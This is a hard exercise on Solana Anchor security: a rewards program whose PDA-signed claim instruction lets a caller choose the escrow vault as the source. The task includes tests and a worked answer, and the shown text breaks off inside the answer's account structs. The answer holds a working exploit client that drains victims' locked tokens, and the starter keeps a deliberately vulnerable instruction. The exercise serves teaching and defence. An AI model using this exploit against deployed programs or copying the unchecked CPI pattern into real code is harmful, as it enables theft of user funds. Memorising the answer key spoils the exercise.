# Problem 1324: PDA Signer Lent to a Caller-Chosen Account

- **Difficulty:** Hard
- **Topics:** Anchor, PDA signer, `invoke_signed` CPI, confused deputy, account binding (`address`), SPL Token vaults, exploit and fix, LiteSVM
- **Source:** Original. Read [Anchor: CPIs with PDA signers](https://www.anchor-lang.com/docs/basics/cpi),
  [Anchor: account constraints (`address`)](https://www.anchor-lang.com/docs/references/account-constraints)
  and [`CpiContext::new_with_signer`](https://docs.rs/anchor-lang/1.2.2/anchor_lang/context/struct.CpiContext.html).

## Real-world context

**From security reviews:** The crytic/solana-lints project, also known as Sealevel Attacks, ships lints for arbitrary CPI, bump, close, owner, signer, sysvar and type cosplay problems ([crytic/solana-lints (Sealevel Attacks)](https://github.com/crytic/solana-lints)).

A PDA that signs CPIs signs for everything it controls, and the signature does not care which
account the caller put in the list. In a review, every `invoke_signed` is traced back to the
accounts it uses, and the question is always the same: which of them did the program check against
its own state, and which did it take from the caller?

## Problem

A rewards program holds two token accounts under one PDA, `Config` at seeds `[b"config"]`:

- `Config { admin, mint, reward_vault, escrow_vault, bump }`. The `reward_vault` (PDA token account
  at seeds `[b"reward_vault"]`) holds the tokens the admin funded for rewards. The `escrow_vault`
  (seeds `[b"escrow_vault"]`) holds the tokens that users locked. **`Config` is the token authority of both**,
  so its signature can move tokens out of either.
- `Grant { owner, claimable }` at `[b"grant", owner]`: what the admin granted `owner` to claim
  (`grant(owner, amount)`, admin only).
- `Lock { owner, amount }` at `[b"lock", owner]`: a user's locked tokens. `lock(amount)` moves tokens
  from the user into the escrow vault; `unlock()` pays the whole lock back from the escrow vault
  and closes the lock.

`claim_reward(amount)` pays `amount` of the user's grant from a `source` token account to a
`destination` of the user's, with `Config` signing the transfer. Both `source` and `destination` are
accounts the caller passes in; the starter only checks that `source` is a token account of this
mint whose authority is `Config`. A sibling instruction, `claim_reward_v1`, is the first release that old
clients still call; it has the same code and must stay as it is, because the exploit test needs it.
Your job has two parts.

1. **Exploit.** Write `attacker::attack`: the transaction instruction of an attacker with a grant of
   `amount` that makes the program pay the claim from the **escrow** vault (the victims' money)
   into the attacker's own token account, through the instruction named by `target`
   (`Target::V1` is `claim_reward_v1`, `Target::Current` is `claim_reward`).
2. **Fix.** Make `claim_reward` pay only from the reward vault recorded in `Config`: any other
   `source` fails with Anchor's `ConstraintAddress` error (2012). Honest claims from the reward
   vault, `lock` and `unlock` keep working.

The tests run real transactions in [LiteSVM](https://docs.rs/litesvm/0.18.4/litesvm/struct.LiteSVM.html).

## Examples

```text
reward vault: 100_000     escrow vault: 8_000 (one victim's lock)     attacker grant: 5_000
attack on claim_reward_v1: source = escrow vault, destination = attacker's account, amount = 5_000
  -> succeeds: the attacker holds 5_000, the escrow vault holds 3_000 but the victim's lock says 8_000,
     and the reward vault is still 100_000
  -> the victim's unlock() now fails with the token program's InsufficientFunds
the same attack on the fixed claim_reward  -> ConstraintAddress (2012); nothing moves
honest claim with source = reward vault   -> works, the grant shrinks by the amount
```

## Constraints

- Do not change `claim_reward_v1`, its accounts, the account structs' fields, the instruction
  signatures or the tests.
- Bind the accounts of the signed CPI to the program's own state; do not special-case the test keys.

## Hints

1. A token account's authority being `Config` proves who may move its tokens, not which of the
   two vaults it is. The state that knows is `config.reward_vault`.
2. `#[account(address = config.reward_vault)]` fails with `ConstraintAddress`.
3. For `attack`, derive the vault addresses with `Pubkey::find_program_address` and build the
   instruction with `crate::accounts::ClaimRewardV1 { .. }.to_account_metas(None)`.

## Starter code

Write your code in [`anchor/practice/p1324_pda_signer_privilege_escalation/src/lib.rs`](../anchor/practice/p1324_pda_signer_privilege_escalation/src/lib.rs) (replace every `todo!(...)`, keep the tests unchanged), then build the program and run its tests:

```bash
cd anchor
cargo build-sbf --manifest-path practice/p1324_pda_signer_privilege_escalation/Cargo.toml
cargo test -p p1324_pda_signer_privilege_escalation_practice
```

```rust
use anchor_lang::prelude::*;
use anchor_spl::token_interface::{
    transfer_checked, Mint, TokenAccount, TokenInterface, TransferChecked,
};

declare_id!("5zBD4SHKdgzjFRR9U778a6KMbXZzZxVQju1U8aVqsSkr");

#[program]
pub mod p1324_pda_signer_privilege_escalation {
    use super::*;

    pub fn initialize(ctx: Context<Initialize>) -> Result<()> {
        ctx.accounts.config.set_inner(Config {
            admin: ctx.accounts.admin.key(),
            mint: ctx.accounts.mint.key(),
            reward_vault: ctx.accounts.reward_vault.key(),
            escrow_vault: ctx.accounts.escrow_vault.key(),
            bump: ctx.bumps.config,
        });
        Ok(())
    }

    pub fn grant(ctx: Context<GrantReward>, owner: Pubkey, amount: u64) -> Result<()> {
        ctx.accounts.grant.set_inner(Grant {
            owner,
            claimable: amount,
        });
        Ok(())
    }

    pub fn lock(ctx: Context<LockTokens>, amount: u64) -> Result<()> {
        let a = ctx.accounts;
        a.lock.set_inner(Lock {
            owner: a.owner.key(),
            amount,
        });
        transfer_checked(
            CpiContext::new(
                a.token_program.key(),
                TransferChecked {
                    from: a.user_token.to_account_info(),
                    mint: a.mint.to_account_info(),
                    to: a.escrow_vault.to_account_info(),
                    authority: a.owner.to_account_info(),
                },
            ),
            amount,
            a.mint.decimals,
        )
    }

    pub fn unlock(ctx: Context<UnlockTokens>) -> Result<()> {
        let a = ctx.accounts;
        pay_from_config(
            &a.config,
            &a.token_program,
            &a.mint,
            &a.escrow_vault,
            &a.user_token,
            a.lock.amount,
        )
    }

    /// The first release of the claim instruction. Old clients still call it: do not change it.
    pub fn claim_reward_v1(ctx: Context<ClaimRewardV1>, amount: u64) -> Result<()> {
        let a = ctx.accounts;
        a.grant.claimable = a
            .grant
            .claimable
            .checked_sub(amount)
            .ok_or(RewardError::InsufficientGrant)?;
        pay_from_config(
            &a.config,
            &a.token_program,
            &a.mint,
            &a.source,
            &a.destination,
            amount,
        )
    }

    pub fn claim_reward(ctx: Context<ClaimReward>, amount: u64) -> Result<()> {
        let a = ctx.accounts;
        a.grant.claimable = a
            .grant
            .claimable
            .checked_sub(amount)
            .ok_or(RewardError::InsufficientGrant)?;
        pay_from_config(
            &a.config,
            &a.token_program,
            &a.mint,
            &a.source,
            &a.destination,
            amount,
        )
    }
}

/// Moves `amount` tokens from `from` to `to`, signed by the `Config` PDA.
fn pay_from_config<'info>(
    config: &Account<'info, Config>,
    token_program: &Interface<'info, TokenInterface>,
    mint: &InterfaceAccount<'info, Mint>,
    from: &InterfaceAccount<'info, TokenAccount>,
    to: &InterfaceAccount<'info, TokenAccount>,
    amount: u64,
) -> Result<()> {
    let seeds: &[&[u8]] = &[b"config", &[config.bump]];
    transfer_checked(
        CpiContext::new_with_signer(
            token_program.key(),
            TransferChecked {
                from: from.to_account_info(),
                mint: mint.to_account_info(),
                to: to.to_account_info(),
                authority: config.to_account_info(),
            },
            &[seeds],
        ),
        amount,
        mint.decimals,
    )
}

/// Client-side code of the exploit test. It is not part of the on-chain program.
#[cfg(not(target_os = "solana"))]
pub mod attacker {
    use super::*;
    use anchor_lang::solana_program::instruction::Instruction;
    use anchor_lang::{InstructionData, ToAccountMetas};

    /// Which claim instruction the attack calls.
    #[derive(Clone, Copy, Debug, PartialEq, Eq)]
    pub enum Target {
        /// `claim_reward_v1`, the first release.
        V1,
        /// `claim_reward`, the current instruction.
        Current,
    }

    /// The attacker's instruction: claim `amount` of the attacker's grant so that the program pays it
    /// out of the escrow vault into `attacker_token`, through the instruction named by `target`.
    pub fn attack(
        attacker: Pubkey,
        mint: Pubkey,
        attacker_token: Pubkey,
        amount: u64,
        target: Target,
    ) -> Instruction {
        todo!("Write your solution here")
    }
}

#[derive(Accounts)]
pub struct Initialize<'info> {
    #[account(mut)]
    pub admin: Signer<'info>,
    #[account(mint::token_program = token_program)]
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(
        init,
        payer = admin,
        space = 8 + Config::INIT_SPACE,
        seeds = [b"config"],
        bump
    )]
    pub config: Account<'info, Config>,
    #[account(
        init,
        payer = admin,
        seeds = [b"reward_vault"],
        bump,
        token::mint = mint,
        token::authority = config,
        token::token_program = token_program
    )]
    pub reward_vault: InterfaceAccount<'info, TokenAccount>,
    #[account(
        init,
        payer = admin,
        seeds = [b"escrow_vault"],
        bump,
        token::mint = mint,
        token::authority = config,
        token::token_program = token_program
    )]
    pub escrow_vault: InterfaceAccount<'info, TokenAccount>,
    pub token_program: Interface<'info, TokenInterface>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
#[instruction(owner: Pubkey)]
pub struct GrantReward<'info> {
    #[account(mut)]
    pub admin: Signer<'info>,
    #[account(seeds = [b"config"], bump = config.bump, has_one = admin)]
    pub config: Account<'info, Config>,
    #[account(
        init,
        payer = admin,
        space = 8 + Grant::INIT_SPACE,
        seeds = [b"grant", owner.as_ref()],
        bump
    )]
    pub grant: Account<'info, Grant>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct LockTokens<'info> {
    #[account(mut)]
    pub owner: Signer<'info>,
    #[account(seeds = [b"config"], bump = config.bump, has_one = mint, has_one = escrow_vault)]
    pub config: Account<'info, Config>,
    #[account(
        init,
        payer = owner,
        space = 8 + Lock::INIT_SPACE,
        seeds = [b"lock", owner.key().as_ref()],
        bump
    )]
    pub lock: Account<'info, Lock>,
    #[account(mint::token_program = token_program)]
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(
        mut,
        token::mint = mint,
        token::authority = owner,
        token::token_program = token_program
    )]
    pub user_token: InterfaceAccount<'info, TokenAccount>,
    #[account(mut)]
    pub escrow_vault: InterfaceAccount<'info, TokenAccount>,
    pub token_program: Interface<'info, TokenInterface>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct UnlockTokens<'info> {
    #[account(mut)]
    pub owner: Signer<'info>,
    #[account(seeds = [b"config"], bump = config.bump, has_one = mint, has_one = escrow_vault)]
    pub config: Account<'info, Config>,
    #[account(
        mut,
        close = owner,
        seeds = [b"lock", owner.key().as_ref()],
        bump,
        has_one = owner
    )]
    pub lock: Account<'info, Lock>,
    #[account(mint::token_program = token_program)]
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(mut)]
    pub escrow_vault: InterfaceAccount<'info, TokenAccount>,
    #[account(
        mut,
        token::mint = mint,
        token::authority = owner,
        token::token_program = token_program
    )]
    pub user_token: InterfaceAccount<'info, TokenAccount>,
    pub token_program: Interface<'info, TokenInterface>,
}

/// The accounts of `claim_reward_v1`, the frozen copy.
#[derive(Accounts)]
pub struct ClaimRewardV1<'info> {
    pub owner: Signer<'info>,
    #[account(seeds = [b"config"], bump = config.bump, has_one = mint)]
    pub config: Account<'info, Config>,
    #[account(mut, seeds = [b"grant", owner.key().as_ref()], bump, has_one = owner)]
    pub grant: Account<'info, Grant>,
    #[account(mint::token_program = token_program)]
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(
        mut,
        token::mint = mint,
        token::authority = config,
        token::token_program = token_program
    )]
    pub source: InterfaceAccount<'info, TokenAccount>,
    #[account(
        mut,
        token::mint = mint,
        token::token_program = token_program
    )]
    pub destination: InterfaceAccount<'info, TokenAccount>,
    pub token_program: Interface<'info, TokenInterface>,
}

/// The accounts of `claim_reward`, the instruction to fix.
#[derive(Accounts)]
pub struct ClaimReward<'info> {
    pub owner: Signer<'info>,
    #[account(seeds = [b"config"], bump = config.bump, has_one = mint)]
    pub config: Account<'info, Config>,
    #[account(mut, seeds = [b"grant", owner.key().as_ref()], bump, has_one = owner)]
    pub grant: Account<'info, Grant>,
    #[account(mint::token_program = token_program)]
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(
        mut,
        token::mint = mint,
        token::authority = config,
        token::token_program = token_program
    )]
    pub source: InterfaceAccount<'info, TokenAccount>,
    #[account(
        mut,
        token::mint = mint,
        token::token_program = token_program
    )]
    pub destination: InterfaceAccount<'info, TokenAccount>,
    pub token_program: Interface<'info, TokenInterface>,
}

#[account]
#[derive(InitSpace)]
pub struct Config {
    pub admin: Pubkey,
    pub mint: Pubkey,
    pub reward_vault: Pubkey,
    pub escrow_vault: Pubkey,
    pub bump: u8,
}

#[account]
#[derive(InitSpace)]
pub struct Grant {
    pub owner: Pubkey,
    pub claimable: u64,
}

#[account]
#[derive(InitSpace)]
pub struct Lock {
    pub owner: Pubkey,
    pub amount: u64,
}

#[error_code]
pub enum RewardError {
    #[msg("the claim is larger than the grant")]
    InsufficientGrant,
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use crate::attacker::{attack, Target};
    use anchor_lang::{InstructionData, ToAccountMetas};
    use anchor_spl::token::ID as TOKEN;
    use anchor_spl::token_2022::spl_token_2022::error::TokenError;
    use anchor_spl::token_2022::spl_token_2022::extension::StateWithExtensions;
    use anchor_spl::token_2022::spl_token_2022::state::Account as TokenState;
    use test_utils::token::{CreateAssociatedTokenAccount, CreateMint, MintTo};
    use test_utils::*;

    const SYSTEM: Pubkey = anchor_lang::system_program::ID;
    const REWARDS: u64 = 100_000;
    const LOCKED: u64 = 8_000;
    const GRANTED: u64 = 5_000;

    fn config_address() -> Pubkey {
        Pubkey::find_program_address(&[b"config"], &ID).0
    }

    fn reward_vault() -> Pubkey {
        Pubkey::find_program_address(&[b"reward_vault"], &ID).0
    }

    fn escrow_vault() -> Pubkey {
        Pubkey::find_program_address(&[b"escrow_vault"], &ID).0
    }

    fn grant_address(owner: &Pubkey) -> Pubkey {
        Pubkey::find_program_address(&[b"grant", owner.as_ref()], &ID).0
    }

    fn lock_address(owner: &Pubkey) -> Pubkey {
        Pubkey::find_program_address(&[b"lock", owner.as_ref()], &ID).0
    }

    fn balance(svm: &LiteSVM, token_account: &Pubkey) -> u64 {
        let account = svm.get_account(token_account).expect("token account");
        StateWithExtensions::<TokenState>::unpack(&account.data)
            .expect("a token account")
            .base
            .amount
    }

    fn claimable(svm: &LiteSVM, owner: &Pubkey) -> u64 {
        let account = svm.get_account(&grant_address(owner)).expect("grant");
        Grant::try_deserialize(&mut account.data.as_slice())
            .expect("a Grant")
            .claimable
    }

    struct World {
        svm: LiteSVM,
        admin: Keypair,
        mint: Pubkey,
        victim: Keypair,
        victim_token: Pubkey,
        attacker: Keypair,
        attacker_token: Pubkey,
    }

    /// The program is initialised, the reward vault holds `REWARDS`, the victim has locked `LOCKED`
    /// and the attacker has an empty token account and a grant of `GRANTED`.
    fn world() -> World {
        let (mut svm, admin) = test_utils::setup!(ID);
        let mint = CreateMint::new(&mut svm, &admin)
            .decimals(6)
            .send()
            .expect("create mint");
        let init = Instruction {
            program_id: ID,
            accounts: accounts::Initialize {
                admin: admin.pubkey(),
                mint,
                config: config_address(),
                reward_vault: reward_vault(),
                escrow_vault: escrow_vault(),
                token_program: TOKEN,
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            data: instruction::Initialize {}.data(),
        };
        send(&mut svm, &admin, &[init], &[]).expect("initialize");
        MintTo::new(&mut svm, &admin, &mint, &reward_vault(), REWARDS)
            .send()
            .expect("fund the reward vault");

        let victim = funded_keypair(&mut svm, 5_000_000_000);
        let victim_token = CreateAssociatedTokenAccount::new(&mut svm, &admin, &mint)
            .owner(&victim.pubkey())
            .send()
            .expect("victim token account");
        MintTo::new(&mut svm, &admin, &mint, &victim_token, LOCKED)
            .send()
            .expect("fund the victim");
        let attacker = funded_keypair(&mut svm, 5_000_000_000);
        let attacker_token = CreateAssociatedTokenAccount::new(&mut svm, &admin, &mint)
            .owner(&attacker.pubkey())
            .send()
            .expect("attacker token account");

        let mut w = World {
            svm,
            admin,
            mint,
            victim,
            victim_token,
            attacker,
            attacker_token,
        };
        let attacker_key = w.attacker.pubkey();
        w.grant(&attacker_key, GRANTED);
        let victim = w.victim.insecure_clone();
        w.lock(&victim, LOCKED);
        w
    }

    impl World {
        fn grant(&mut self, owner: &Pubkey, amount: u64) {
            let ix = Instruction {
                program_id: ID,
                accounts: accounts::GrantReward {
                    admin: self.admin.pubkey(),
                    config: config_address(),
                    grant: grant_address(owner),
                    system_program: SYSTEM,
                }
                .to_account_metas(None),
                data: instruction::Grant {
                    owner: *owner,
                    amount,
                }
                .data(),
            };
            send(&mut self.svm, &self.admin, &[ix], &[]).expect("grant");
        }

        fn lock(&mut self, owner: &Keypair, amount: u64) {
            let ix = Instruction {
                program_id: ID,
                accounts: accounts::LockTokens {
                    owner: owner.pubkey(),
                    config: config_address(),
                    lock: lock_address(&owner.pubkey()),
                    mint: self.mint,
                    user_token: self.victim_token,
                    escrow_vault: escrow_vault(),
                    token_program: TOKEN,
                    system_program: SYSTEM,
                }
                .to_account_metas(None),
                data: instruction::Lock { amount }.data(),
            };
            send(&mut self.svm, owner, &[ix], &[]).expect("lock");
        }

        fn unlock(&mut self, owner: &Keypair, user_token: Pubkey) -> TransactionResult {
            let ix = Instruction {
                program_id: ID,
                accounts: accounts::UnlockTokens {
                    owner: owner.pubkey(),
                    config: config_address(),
                    lock: lock_address(&owner.pubkey()),
                    mint: self.mint,
                    escrow_vault: escrow_vault(),
                    user_token,
                    token_program: TOKEN,
                }
                .to_account_metas(None),
                data: instruction::Unlock {}.data(),
            };
            send(&mut self.svm, owner, &[ix], &[])
        }

        fn run_attack(&mut self, amount: u64, target: Target) -> TransactionResult {
            let ix = attack(
                self.attacker.pubkey(),
                self.mint,
                self.attacker_token,
                amount,
                target,
            );
            send(&mut self.svm, &self.attacker, &[ix], &[])
        }

        /// An honest claim: `source` is the reward vault.
        fn honest_claim(&mut self, amount: u64) -> TransactionResult {
            let ix = Instruction {
                program_id: ID,
                accounts: accounts::ClaimReward {
                    owner: self.attacker.pubkey(),
                    config: config_address(),
                    grant: grant_address(&self.attacker.pubkey()),
                    mint: self.mint,
                    source: reward_vault(),
                    destination: self.attacker_token,
                    token_program: TOKEN,
                }
                .to_account_metas(None),
                data: instruction::ClaimReward { amount }.data(),
            };
            send(&mut self.svm, &self.attacker, &[ix], &[])
        }

        /// The books and the vaults agree: the escrow holds what the victim locked.
        #[track_caller]
        fn assert_escrow_intact(&self) {
            assert_eq!(balance(&self.svm, &escrow_vault()), LOCKED);
            assert_eq!(balance(&self.svm, &self.attacker_token), 0);
        }
    }

    #[test]
    fn the_attack_pays_a_claim_out_of_the_victims_escrow() {
        let mut w = world();
        assert_eq!(balance(&w.svm, &reward_vault()), REWARDS);
        assert_eq!(balance(&w.svm, &escrow_vault()), LOCKED);
        w.run_attack(GRANTED, Target::V1)
            .expect("claim_reward_v1 accepts any source of the program");
        assert_eq!(balance(&w.svm, &w.attacker_token), GRANTED);
        assert_eq!(balance(&w.svm, &escrow_vault()), LOCKED - GRANTED);
        assert_eq!(
            balance(&w.svm, &reward_vault()),
            REWARDS,
            "the reward vault was never touched"
        );
        assert_eq!(claimable(&w.svm, &w.attacker.pubkey()), 0);
        // The broken invariant: the lock says 8_000, the escrow vault holds 3_000.
        let victim = w.victim.insecure_clone();
        let victim_token = w.victim_token;
        let result = w.unlock(&victim, victim_token);
        assert_eq!(
            custom_error(&result),
            Some(TokenError::InsufficientFunds as u32),
            "the victim cannot unlock in full any more: {result:?}"
        );
        assert_eq!(balance(&w.svm, &victim_token), 0);
    }

    #[test]
    fn the_fixed_claim_rejects_the_same_attack() {
        let mut w = world();
        let result = w.run_attack(GRANTED, Target::Current);
        assert_eq!(
            custom_error(&result),
            Some(anchor_lang::error::ErrorCode::ConstraintAddress as u32),
            "{result:?}"
        );
        w.assert_escrow_intact();
        assert_eq!(claimable(&w.svm, &w.attacker.pubkey()), GRANTED);
        let victim = w.victim.insecure_clone();
        let victim_token = w.victim_token;
        w.unlock(&victim, victim_token)
            .expect("the victim unlocks in full");
        assert_eq!(balance(&w.svm, &victim_token), LOCKED);
    }

    #[test]
    fn honest_claims_are_paid_from_the_reward_vault() {
        let mut w = world();
        w.honest_claim(2_000).expect("a claim within the grant");
        assert_eq!(balance(&w.svm, &w.attacker_token), 2_000);
        assert_eq!(balance(&w.svm, &reward_vault()), REWARDS - 2_000);
        assert_eq!(claimable(&w.svm, &w.attacker.pubkey()), GRANTED - 2_000);
        assert_eq!(balance(&w.svm, &escrow_vault()), LOCKED);
        // The escrow is still out of reach.
        let result = w.run_attack(1_000, Target::Current);
        assert_eq!(
            custom_error(&result),
            Some(anchor_lang::error::ErrorCode::ConstraintAddress as u32)
        );
        assert_eq!(balance(&w.svm, &escrow_vault()), LOCKED);
    }

    #[test]
    fn a_claim_cannot_exceed_the_grant() {
        let mut w = world();
        let result = w.honest_claim(GRANTED + 1);
        assert_eq!(
            custom_error(&result),
            Some(u32::from(RewardError::InsufficientGrant))
        );
        w.honest_claim(GRANTED).expect("exactly the grant");
        assert_eq!(claimable(&w.svm, &w.attacker.pubkey()), 0);
        let result = w.run_attack(1, Target::Current);
        assert_eq!(
            custom_error(&result),
            Some(anchor_lang::error::ErrorCode::ConstraintAddress as u32)
        );
        assert_eq!(balance(&w.svm, &escrow_vault()), LOCKED);
    }

    #[test]
    fn lock_and_unlock_round_trip() {
        let mut w = world();
        let victim = w.victim.insecure_clone();
        let victim_token = w.victim_token;
        assert_eq!(balance(&w.svm, &victim_token), 0, "everything is locked");
        w.unlock(&victim, victim_token).expect("unlock");
        assert_eq!(balance(&w.svm, &victim_token), LOCKED);
        assert_eq!(balance(&w.svm, &escrow_vault()), 0);
        assert!(
            w.svm.get_account(&lock_address(&victim.pubkey())).is_none(),
            "the lock is closed"
        );
        // Locking again (a new lock account) and the escrow stays out of the attacker's reach.
        w.lock(&victim, 3_000);
        let result = w.run_attack(500, Target::Current);
        assert_eq!(
            custom_error(&result),
            Some(anchor_lang::error::ErrorCode::ConstraintAddress as u32)
        );
        assert_eq!(balance(&w.svm, &escrow_vault()), 3_000);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** A PDA signature is a capability, not a statement about one account. `Config` is the
authority of two token accounts, so any instruction that signs a transfer with it must say which
of the two it means. The starter only demanded that `source` be owned (as a token account) by
`Config`, which both vaults satisfy, so the caller picked the vault: the claim was paid out of
the escrow, the victims' locked tokens, while the reward vault stayed full. The books then said
the escrow held 8_000 and the token program knew it held 3_000. The attack is to name the
`escrow_vault` as `source` (still a token account of this mint with `Config` as authority).

The fix ties the account to the state: `address = config.reward_vault` on `source`. A second
defence is to give each purpose its own authority PDA (for example seeds `[b"reward_auth"]` and
`[b"escrow_auth"]`), so that a signature for one vault is useless for the other.

**Rust concepts:** `CpiContext::new_with_signer` with PDA seeds, the `address` constraint,
`token::authority`, building instructions with `ToAccountMetas` and `InstructionData`,
`#[cfg(not(target_os = "solana"))]` for host-only code.

```rust
use anchor_lang::prelude::*;
use anchor_spl::token_interface::{
    transfer_checked, Mint, TokenAccount, TokenInterface, TransferChecked,
};

declare_id!("5zBD4SHKdgzjFRR9U778a6KMbXZzZxVQju1U8aVqsSkr");

#[program]
pub mod p1324_pda_signer_privilege_escalation {
    use super::*;

    pub fn initialize(ctx: Context<Initialize>) -> Result<()> {
        ctx.accounts.config.set_inner(Config {
            admin: ctx.accounts.admin.key(),
            mint: ctx.accounts.mint.key(),
            reward_vault: ctx.accounts.reward_vault.key(),
            escrow_vault: ctx.accounts.escrow_vault.key(),
            bump: ctx.bumps.config,
        });
        Ok(())
    }

    pub fn grant(ctx: Context<GrantReward>, owner: Pubkey, amount: u64) -> Result<()> {
        ctx.accounts.grant.set_inner(Grant {
            owner,
            claimable: amount,
        });
        Ok(())
    }

    pub fn lock(ctx: Context<LockTokens>, amount: u64) -> Result<()> {
        let a = ctx.accounts;
        a.lock.set_inner(Lock {
            owner: a.owner.key(),
            amount,
        });
        transfer_checked(
            CpiContext::new(
                a.token_program.key(),
                TransferChecked {
                    from: a.user_token.to_account_info(),
                    mint: a.mint.to_account_info(),
                    to: a.escrow_vault.to_account_info(),
                    authority: a.owner.to_account_info(),
                },
            ),
            amount,
            a.mint.decimals,
        )
    }

    pub fn unlock(ctx: Context<UnlockTokens>) -> Result<()> {
        let a = ctx.accounts;
        pay_from_config(
            &a.config,
            &a.token_program,
            &a.mint,
            &a.escrow_vault,
            &a.user_token,
            a.lock.amount,
        )
    }

    /// The first release of the claim instruction. Old clients still call it: do not change it.
    pub fn claim_reward_v1(ctx: Context<ClaimRewardV1>, amount: u64) -> Result<()> {
        let a = ctx.accounts;
        a.grant.claimable = a
            .grant
            .claimable
            .checked_sub(amount)
            .ok_or(RewardError::InsufficientGrant)?;
        pay_from_config(
            &a.config,
            &a.token_program,
            &a.mint,
            &a.source,
            &a.destination,
            amount,
        )
    }

    pub fn claim_reward(ctx: Context<ClaimReward>, amount: u64) -> Result<()> {
        let a = ctx.accounts;
        a.grant.claimable = a
            .grant
            .claimable
            .checked_sub(amount)
            .ok_or(RewardError::InsufficientGrant)?;
        pay_from_config(
            &a.config,
            &a.token_program,
            &a.mint,
            &a.source,
            &a.destination,
            amount,
        )
    }
}

/// Moves `amount` tokens from `from` to `to`, signed by the `Config` PDA.
fn pay_from_config<'info>(
    config: &Account<'info, Config>,
    token_program: &Interface<'info, TokenInterface>,
    mint: &InterfaceAccount<'info, Mint>,
    from: &InterfaceAccount<'info, TokenAccount>,
    to: &InterfaceAccount<'info, TokenAccount>,
    amount: u64,
) -> Result<()> {
    let seeds: &[&[u8]] = &[b"config", &[config.bump]];
    transfer_checked(
        CpiContext::new_with_signer(
            token_program.key(),
            TransferChecked {
                from: from.to_account_info(),
                mint: mint.to_account_info(),
                to: to.to_account_info(),
                authority: config.to_account_info(),
            },
            &[seeds],
        ),
        amount,
        mint.decimals,
    )
}

/// Client-side code of the exploit test. It is not part of the on-chain program.
#[cfg(not(target_os = "solana"))]
pub mod attacker {
    use super::*;
    use anchor_lang::solana_program::instruction::Instruction;
    use anchor_lang::{InstructionData, ToAccountMetas};

    /// Which claim instruction the attack calls.
    #[derive(Clone, Copy, Debug, PartialEq, Eq)]
    pub enum Target {
        /// `claim_reward_v1`, the first release.
        V1,
        /// `claim_reward`, the current instruction.
        Current,
    }

    /// The attacker's instruction: claim `amount` of the attacker's grant so that the program pays it
    /// out of the escrow vault into `attacker_token`, through the instruction named by `target`.
    pub fn attack(
        attacker: Pubkey,
        mint: Pubkey,
        attacker_token: Pubkey,
        amount: u64,
        target: Target,
    ) -> Instruction {
        let config = Pubkey::find_program_address(&[b"config"], &crate::ID).0;
        let grant = Pubkey::find_program_address(&[b"grant", attacker.as_ref()], &crate::ID).0;
        let escrow_vault = Pubkey::find_program_address(&[b"escrow_vault"], &crate::ID).0;
        let token_program = anchor_spl::token::ID;
        let (accounts, data) = match target {
            Target::V1 => (
                crate::accounts::ClaimRewardV1 {
                    owner: attacker,
                    config,
                    grant,
                    mint,
                    source: escrow_vault,
                    destination: attacker_token,
                    token_program,
                }
                .to_account_metas(None),
                crate::instruction::ClaimRewardV1 { amount }.data(),
            ),
            Target::Current => (
                crate::accounts::ClaimReward {
                    owner: attacker,
                    config,
                    grant,
                    mint,
                    source: escrow_vault,
                    destination: attacker_token,
                    token_program,
                }
                .to_account_metas(None),
                crate::instruction::ClaimReward { amount }.data(),
            ),
        };
        Instruction {
            program_id: crate::ID,
            accounts,
            data,
        }
    }
}

#[derive(Accounts)]
pub struct Initialize<'info> {
    #[account(mut)]
    pub admin: Signer<'info>,
    #[account(mint::token_program = token_program)]
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(
        init,
        payer = admin,
        space = 8 + Config::INIT_SPACE,
        seeds = [b"config"],
        bump
    )]
    pub config: Account<'info, Config>,
    #[account(
        init,
        payer = admin,
        seeds = [b"reward_vault"],
        bump,
        token::mint = mint,
        token::authority = config,
        token::token_program = token_program
    )]
    pub reward_vault: InterfaceAccount<'info, TokenAccount>,
    #[account(
        init,
        payer = admin,
        seeds = [b"escrow_vault"],
        bump,
        token::mint = mint,
        token::authority = config,
        token::token_program = token_program
    )]
    pub escrow_vault: InterfaceAccount<'info, TokenAccount>,
    pub token_program: Interface<'info, TokenInterface>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
#[instruction(owner: Pubkey)]
pub struct GrantReward<'info> {
    #[account(mut)]
    pub admin: Signer<'info>,
    #[account(seeds = [b"config"], bump = config.bump, has_one = admin)]
    pub config: Account<'info, Config>,
    #[account(
        init,
        payer = admin,
        space = 8 + Grant::INIT_SPACE,
        seeds = [b"grant", owner.as_ref()],
        bump
    )]
    pub grant: Account<'info, Grant>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct LockTokens<'info> {
    #[account(mut)]
    pub owner: Signer<'info>,
    #[account(seeds = [b"config"], bump = config.bump, has_one = mint, has_one = escrow_vault)]
    pub config: Account<'info, Config>,
    #[account(
        init,
        payer = owner,
        space = 8 + Lock::INIT_SPACE,
        seeds = [b"lock", owner.key().as_ref()],
        bump
    )]
    pub lock: Account<'info, Lock>,
    #[account(mint::token_program = token_program)]
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(
        mut,
        token::mint = mint,
        token::authority = owner,
        token::token_program = token_program
    )]
    pub user_token: InterfaceAccount<'info, TokenAccount>,
    #[account(mut)]
    pub escrow_vault: InterfaceAccount<'info, TokenAccount>,
    pub token_program: Interface<'info, TokenInterface>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct UnlockTokens<'info> {
    #[account(mut)]
    pub owner: Signer<'info>,
    #[account(seeds = [b"config"], bump = config.bump, has_one = mint, has_one = escrow_vault)]
    pub config: Account<'info, Config>,
    #[account(
        mut,
        close = owner,
        seeds = [b"lock", owner.key().as_ref()],
        bump,
        has_one = owner
    )]
    pub lock: Account<'info, Lock>,
    #[account(mint::token_program = token_program)]
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(mut)]
    pub escrow_vault: InterfaceAccount<'info, TokenAccount>,
    #[account(
        mut,
        token::mint = mint,
        token::authority = owner,
